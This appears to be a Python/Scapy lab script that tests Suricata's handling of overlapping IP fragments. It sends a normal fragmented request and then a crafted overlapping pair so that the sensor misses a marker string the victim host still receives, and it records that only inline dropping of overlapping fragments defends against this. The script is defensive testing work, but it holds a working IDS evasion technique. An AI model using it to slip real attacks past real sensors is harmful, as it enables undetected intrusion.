#!/usr/bin/env python3
"""
T4 - Advanced: overlapping IP fragments (Ptacek-Newsham insertion/evasion).

Two fragments claim an overlapping byte range (bytes 24-31) with conflicting
data. Fragment A carries benign filler ('ZZZZZZZZ') where fragment B carries
the real '/secret-' bytes. Under first-wins reassembly (Suricata's default),
the sensor keeps A's filler and reassembles 'GET ZZZZZZZZattack', so
/secret-attack never forms and the attack evades (rule sid:1000040 does not
fire). The Linux victim reassembles the other way and sees the real attack:
sensor and host disagree. No reassembly policy (windows/linux/bsd-right)
flipped this in Suricata 8.0.8, and the ipv4.frag_overlap decoder event was
not raised, so the only reliable defence is to drop overlapping fragments
inline.

Run on the attacker (Kali) as root:
    sudo python3 t4_overlap.py

Capture alongside:
    sudo tcpdump -i eth0 -w t4_overlap.pcap host 10.0.0.20
"""
from scapy.all import IP, TCP, Raw, fragment, send

VICTIM = "10.0.0.20"

# (1) Sanity: a normal fragmented request, should be detected (confirms the
#     ip content rule matches reassembled fragments at all).
sane = IP(dst=VICTIM, id=0xA001) / TCP(sport=40002, dport=80, flags="PA", seq=1) \
    / b"GET /secret-attack HTTP/1.1\r\n\r\n"
print("[*] sending sanity (non-overlapping, should be detected)")
send(fragment(sane, fragsize=8))

# (2) Overlap: conflicting bytes in the overlap region (bytes 24-31 = '/secret-').
tcp_hdr = bytes(TCP(sport=40001, dport=80, flags="PA", seq=1000))   # 20-byte TCP header
honest = tcp_hdr + b"GET /secret-attack HTTP/1.1\r\n\r\n"
honest += b"\x00" * ((8 - len(honest) % 8) % 8)                     # pad to a multiple of 8
benign = bytearray(honest)
benign[24:32] = b"ZZZZZZZZ"                                         # hide '/secret-'
ipid = 0xA002
fragA = IP(dst=VICTIM, id=ipid, proto=6, flags="MF", frag=0) / Raw(load=bytes(benign[0:32]))  # bytes 0-31
fragB = IP(dst=VICTIM, id=ipid, proto=6, flags=0,     frag=3) / Raw(load=bytes(honest[24:]))  # bytes 24-55
print("[*] sending overlapping fragments")
send([fragA, fragB])
